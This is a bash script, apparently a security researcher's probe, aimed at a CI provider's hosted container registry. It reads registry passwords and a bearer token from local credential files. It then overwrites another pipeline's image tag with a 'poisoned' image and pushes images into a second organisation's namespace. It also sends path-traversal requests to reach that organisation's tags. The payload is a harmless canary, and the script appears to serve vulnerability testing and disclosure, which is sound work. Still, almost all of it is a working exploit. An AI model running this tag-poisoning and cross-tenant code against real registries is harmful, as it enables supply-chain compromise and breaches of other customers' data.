#!/usr/bin/env bash
# Lane: internal container registry — A2 CROSS-PIPELINE job (org A, second pipeline, same hosted cluster).
# Pulls A1's canary, overwrites its tag, then re-reads to prove tag poisoning. Canary only.
set +e
say() { echo; echo "### $*"; }
req() {
  local label="$1"; shift
  local c
  c=$(curl -sS -m 20 -o /tmp/r.body -w '%{http_code}' "$@")
  echo "[$label] code=$c body=$(head -c 320 /tmp/r.body 2>/dev/null | tr '\n' ' ')"
}
read_canary_from_image() { # $1 image ref -> prints canary.txt from the image without running it
  local img="$1" cid
  cid=$(docker create "$img" 2>/dev/null) || return 1
  docker export "$cid" 2>/dev/null | tar -xO ./canary.txt 2>/dev/null || docker export "$cid" 2>/dev/null | tar -xO canary.txt 2>/dev/null
  docker rm "$cid" >/dev/null 2>&1
}

REG="${BUILDKITE_HOSTED_REGISTRY_URL:-}"; HOST="${REG%%/*}"; NS="${REG#*/}"
TAG="${A_TAG:-}"; B_NS="${B_NS:-}"; B_TAG="${B_TAG:-}"
POISON_TAG="${CANARY_TAG:-zzpoison$(date +%s)}"
ORG="$BUILDKITE_ORGANIZATION_SLUG"; PIPE="$BUILDKITE_PIPELINE_SLUG"; BN="$BUILDKITE_BUILD_NUMBER"

say "CONTEXT org=$ORG pipeline=$PIPE build=$BN"
echo "REG=$REG TAG=$TAG B_NS=$B_NS B_TAG=$B_TAG"
PW=$(python3 -c 'import json;print(json.load(open("/tmp/nsc/.docker/config.json"))["auths"]["nscr.io"]["password"])' 2>/dev/null)
T=$(python3 -c 'import json;print(json.load(open("/var/run/nsc/token.json"))["bearer_token"])' 2>/dev/null)
BASIC=$(printf 'token:%s' "$PW" | base64 -w0)
echo "pw_sha12=$(printf %s "$PW" | sha256sum | cut -c1-12)"
echo "pw_equals_workload=$([ "$PW" = "$T" ] && echo yes || echo no)"
echo "auth_hosts=$(python3 -c 'import json;print(",".join(sorted(json.load(open("/tmp/nsc/.docker/config.json"))["auths"].keys())))' 2>/dev/null)"
say "PROVIDER CLI: nsc registry list (read-only)"
timeout 25 nsc registry list 2>&1 | head -25
timeout 15 nsc registry describe --help 2>&1 | head -12
printf '%s' "$PW" | docker login "$HOST" -u token --password-stdin >/dev/null 2>&1

if [ -z "$TAG" ]; then say "NO A_TAG; abort"; exit 0; fi

say "CROSS-PIPELINE READ: pull A1's image by tag from a DIFFERENT pipeline"
docker pull -q "$REG/zz-canary:$TAG" >/tmp/pull1.out 2>&1
echo "A2_pull_A1_rc=$? out=$(tail -c 300 /tmp/pull1.out | tr '\n' ' ')"
echo "A2_digest_before=$(docker inspect --format '{{index .RepoDigests 0}}' "$REG/zz-canary:$TAG" 2>/dev/null)"
echo "A2_content_before=[$(read_canary_from_image "$REG/zz-canary:$TAG" | head -3 | tr '\n' '|')]"
req a2_tags -H "Authorization: Basic $BASIC" "https://$HOST/v2/$NS/zz-canary/tags/list"

say "CROSS-PIPELINE WRITE: overwrite A1's tag with a poisoned image"
mkdir -p /root/canary/rootfs
printf 'CANARY=POISONED_BY_A2 pipeline=%s build=%s at=%s\n' "$PIPE" "$BN" "$(date -u +%FT%TZ)" > /root/canary/rootfs/canary.txt
printf '#!/bin/sh\necho CANARY_CMD_EXECUTED_FROM_A2_POISON\nexit 0\n' > /root/canary/rootfs/canary-cmd
chmod +x /root/canary/rootfs/canary-cmd
tar -C /root/canary/rootfs -cf /root/canary/rootfs.tar .
cat /root/canary/rootfs.tar | docker import --change 'CMD ["/canary-cmd"]' - zz-poison:local >/dev/null 2>&1
docker tag zz-poison:local "$REG/zz-canary:$TAG"
docker push "$REG/zz-canary:$TAG" >/tmp/push2.out 2>&1
echo "A2_overwrite_push_rc=$? out=$(tail -c 300 /tmp/push2.out | tr '\n' ' ')"
echo "A2_digest_after=$(docker inspect --format '{{index .RepoDigests 0}}' "$REG/zz-canary:$TAG" 2>/dev/null)"
req a2_tags_after -H "Authorization: Basic $BASIC" "https://$HOST/v2/$NS/zz-canary/tags/list"

say "VICTIM CONSUMPTION: fresh pull by tag after overwrite"
docker pull -q "$REG/zz-canary:$TAG" >/tmp/pull2.out 2>&1
echo "A2_repull_rc=$?"
echo "A2_content_after=[$(read_canary_from_image "$REG/zz-canary:$TAG" | head -3 | tr '\n' '|')]"

if [ -n "$B_NS" ] && [ -n "$B_TAG" ]; then
  say "CROSS-ORG: A credential -> B namespace $B_NS"
  req xtenant_b_tags_basic -H "Authorization: Basic $BASIC" "https://$HOST/v2/$B_NS/zz-canary/tags/list"
  req xtenant_b_tags_bearer -H "Authorization: Bearer $T" "https://$HOST/v2/$B_NS/zz-canary/tags/list"
  req xtenant_b_manifest -H "Authorization: Basic $BASIC" -H 'Accept: application/vnd.oci.image.manifest.v1+json' "https://$HOST/v2/$B_NS/zz-canary/manifests/$B_TAG"
  docker pull -q "$HOST/$B_NS/zz-canary:$B_TAG" >/tmp/xtpullb.out 2>&1
  echo "A_pull_B_image_rc=$? out=$(tail -c 300 /tmp/xtpullb.out | tr '\n' ' ')"
  docker tag zz-poison:local "$HOST/$B_NS/zz-xtenant-poison-a:$POISON_TAG"
  docker push "$HOST/$B_NS/zz-xtenant-poison-a:$POISON_TAG" >/tmp/xtpushb.out 2>&1
  echo "A_push_to_B_ns_rc=$? out=$(tail -c 400 /tmp/xtpushb.out | tr '\n' ' ')"
  req xtenant_b_write_readback -H "Authorization: Basic $BASIC" "https://$HOST/v2/$B_NS/zz-xtenant-poison-a/tags/list"
  say "CROSS-ORG PATH TRAVERSAL A->B (raw and followed; GET only)"
  for p in \
    "/v2/$NS/../$B_NS/zz-canary/tags/list" \
    "/v2/$NS/%2e%2e/$B_NS/zz-canary/tags/list" \
    "/v2/$NS/%2e%2e%2f$B_NS%2fzz-canary%2ftags%2flist" \
    "/v2/$NS%2f..%2f$B_NS%2fzz-canary%2ftags%2flist" ; do
    curl -sS -m 15 --path-as-is -o /tmp/r.body -D /tmp/rhdr -w '%{http_code}' -H "Authorization: Basic $BASIC" "https://$HOST$p" >/tmp/rcode
    echo "[axtrav $p] code=$(cat /tmp/rcode) loc=$(grep -i '^location:' /tmp/rhdr | tr -d '\r' | head -1) body=$(head -c 160 /tmp/r.body | tr '\n' ' ')"
    curl -sS -m 15 --path-as-is -L -o /tmp/r.body -D /tmp/rhdr -w '%{http_code}' -H "Authorization: Basic $BASIC" "https://$HOST$p" >/tmp/rcode
    echo "[axtrav-L $p] code=$(cat /tmp/rcode) body=$(head -c 160 /tmp/r.body | tr '\n' ' ')"
  done
fi

say "A2 RESULT"
echo "A2_POISON_TAG=$POISON_TAG"
